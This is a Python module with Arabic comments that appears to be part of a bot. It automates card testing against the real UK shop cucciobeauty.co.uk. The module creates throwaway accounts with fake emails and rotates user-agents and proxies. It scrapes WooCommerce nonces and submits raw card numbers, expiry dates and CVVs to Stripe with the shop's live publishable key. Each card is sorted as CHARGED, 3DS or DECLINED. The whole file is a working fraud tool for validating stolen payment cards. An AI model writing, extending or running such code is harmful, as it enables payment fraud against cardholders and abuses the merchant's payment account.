"""stripe_auth.py — نسخة من الكود الأصلي (cucciobeauty.co.uk) مغلّفة للبوت.
نفس المنطق حرفياً، لكن:
- بدون CLI (لا input، لا print، لا spinner)
- ترجع dict موحد مع engine.ShopifyChecker
"""
import asyncio
import random
import re
import secrets
import time
from datetime import datetime

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PROXY_TARGET = "https://sakukshop.com/"
PROXY_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36"
)
PROXY_SCHEMES = ("http", "https", "socks4", "socks4a", "socks5", "socks5h")

Browser = [
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
]

STRIPE_ERRORS_AR = {
    "Your card was declined.": "البطاقة مرفوضة من البنك",
    "Your card has insufficient funds.": "رصيد غير كافٍ",
    "Your card number is incorrect.": "رقم البطاقة غير صحيح",
    "Your card's security code is incorrect.": "رمز CVV غير صحيح",
    "Your card has expired.": "البطاقة منتهية الصلاحية",
    "Your card's expiration year is invalid.": "سنة الانتهاء غير صحيحة",
    "Your card's expiration month is invalid.": "شهر الانتهاء غير صحيح",
    "Your card does not support this type of purchase.": "البطاقة لا تدعم هذا النوع من الشراء",
    "Your card was declined. This transaction requires authentication.": "البطاقة تحتاج تحقق 3D",
    "An error occurred while processing your card. Try again in a little bit.": "خطأ في معالجة البطاقة",
    "The card number is not a valid credit card number.": "رقم البطاقة غير صالح",
}


def _ar(msg):
    if not msg:
        return "مرفوضة"
    for en, ar in STRIPE_ERRORS_AR.items():
        if en.lower() in msg.lower():
            return ar
    return msg[:100]


def gstr(source, start, end):
    try:
        return source.split(start, 1)[1].split(end, 1)[0]
    except IndexError:
        return ""


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع dict {cc, mm, yy, cvv} أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


def _parse_proxy(raw):
    text = (raw or "").strip().strip("'\"")
    if not text:
        return None
    scheme = "http"
    if "://" in text:
        scheme, text = text.split("://", 1)
        scheme = scheme.strip().lower()
        if scheme not in PROXY_SCHEMES:
            return None
    auth = ""
    if "@" in text:
        creds, text = text.rsplit("@", 1)
        auth = creds + "@"
    return {"url": f"{scheme}://{auth}{text}"}


class StripeAuth:
    """واجهة async موحدة مع engine.ShopifyChecker."""

    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        return await asyncio.to_thread(
            self._donate, cc, mm, yy, cvv, proxy, log)

    def _donate(self, cc, mm, yy, cvv, proxy, log):
        """نفس donate() الأصلي حرفياً لكن ترجع dict."""
        t0 = time.time()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": "cucciobeauty.co.uk",
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        email = f"{secrets.token_hex(3)}{int(time.time()*1000)%100000}@{random.choice(['gmail.com','yahoo.com','outlook.com','proton.me','icloud.com','hotmail.com','yandex.com'])}"
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        brwser = random.choice(Browser)

        ss = requests.Session()
        if proxy:
            parsed = _parse_proxy(proxy)
            if parsed:
                ss.proxies.update({"http": parsed["url"], "https": parsed["url"]})
                _log(f"proxy: {parsed['url'][:40]}")

        try:
            # ─── 1) زيارة /my-account/ ───
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'dnt': '1',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'none',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            }
            response = ss.get('https://cucciobeauty.co.uk/my-account/', headers=headers, timeout=30, verify=False)
            regnonce = gstr(response.text, 'name="woocommerce-register-nonce" value="', '"')
            if not regnonce:
                result["message"] = "فشل جلب nonce التسجيل"
                result["elapsed"] = int(time.time() - t0)
                return result

            # ─── 2) تسجيل ───
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'content-type': 'application/x-www-form-urlencoded',
                'dnt': '1',
                'origin': 'https://cucciobeauty.co.uk',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': 'https://cucciobeauty.co.uk/my-account/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            }
            data = {
                'email': email,
                'mailchimp_woocommerce_newsletter': '1',
                'woocommerce-register-nonce': regnonce,
                '_wp_http_referer': '/my-account/',
                'register': 'Register',
            }
            ss.post('https://cucciobeauty.co.uk/my-account/', headers=headers, data=data, timeout=30, verify=False)

            # ─── 3) /my-account/payment-methods/ ───
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'dnt': '1',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': 'https://cucciobeauty.co.uk/my-account/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            }
            ss.get('https://cucciobeauty.co.uk/my-account/payment-methods/', headers=headers, timeout=30, verify=False)

            # ─── 4) /my-account/add-payment-method/ ───
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9,id;q=0.8',
                'cache-control': 'no-cache',
                'dnt': '1',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': 'https://cucciobeauty.co.uk/my-account/payment-methods/',
                'sec-ch-ua': '"Not:A-Brand";v="8", "Chromium";v="156", "Brave";v="156"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            }
            response = ss.get('https://cucciobeauty.co.uk/my-account/add-payment-method/', headers=headers, timeout=30, verify=False)
            create_payment_intent = gstr(response.text, 'createAndConfirmSetupIntentNonce":"', '"')
            if not create_payment_intent:
                result["message"] = "فشل جلب nonce الدفع"
                result["elapsed"] = int(time.time() - t0)
                return result

            # ─── 5) Stripe payment_methods ───
            headers = {
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
            }
            data = f'type=card&card[number]={cc}&card[cvc]={cvv}&card[exp_year]={yy}&card[exp_month]={mm}&allow_redisplay=unspecified&billing_details[address][country]=GB&key=pk_live_51JEunOFB9sxchd5wgpRZnP6VAcniiIT3GWrIFzvKSFRDhg8i8Y02LWk7DpmumzYLOfX5sv7yQJllm3Ir7pqSCBNq00eOAzeWWn&_stripe_version=2025-09-30.clover'
            response = ss.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=30, verify=False)

            idpm = gstr(response.text, '"id": "', '"')
            if not idpm:
                message = gstr(response.text, '"message": "', '"')
                result["status"] = "DECLINED"
                result["message"] = _ar(message)
                result["elapsed"] = int(time.time() - t0)
                return result

            # ─── 6) تأكيد SetupIntent ───
            headers = {
                'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': 'https://cucciobeauty.co.uk',
                'referer': 'https://cucciobeauty.co.uk/my-account/add-payment-method/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36',
                'x-requested-with': 'XMLHttpRequest',
            }
            data = {
                'action': 'wc_stripe_create_and_confirm_setup_intent',
                'wc-stripe-payment-method': idpm,
                'wc-stripe-payment-type': 'card',
                '_ajax_nonce': create_payment_intent,
            }
            response = ss.post('https://cucciobeauty.co.uk/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=30, verify=False)

            try:
                res = response.json()
            except Exception:
                result["message"] = "رد غير JSON"
                result["elapsed"] = int(time.time() - t0)
                return result

            data = res.get("data", {}) if isinstance(res, dict) else {}
            status = data.get("status")
            seti_id = data.get("id")

            if status == "succeeded":
                result["status"] = "CHARGED"
                result["message"] = "تم التحقق بنجاح (SetupIntent succeeded)"
                result["order"] = seti_id
                result["elapsed"] = int(time.time() - t0)
                return result

            if status == "requires_action":
                result["status"] = "3DS"
                result["message"] = "تحتاج تحقق 3D Secure"
                result["elapsed"] = int(time.time() - t0)
                return result

            message1 = gstr(response.text, '"message":"', '"')
            if message1:
                result["status"] = "DECLINED"
                result["message"] = _ar(message1)
            else:
                result["status"] = "DECLINED"
                result["message"] = f"مرفوضة ({status or 'unknown'})"
            result["elapsed"] = int(time.time() - t0)
            return result

        except requests.Timeout:
            result["message"] = "مهلة"
        except requests.ConnectionError:
            result["message"] = "فشل الاتصال"
        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}"

        result["elapsed"] = int(time.time() - t0)
        return result
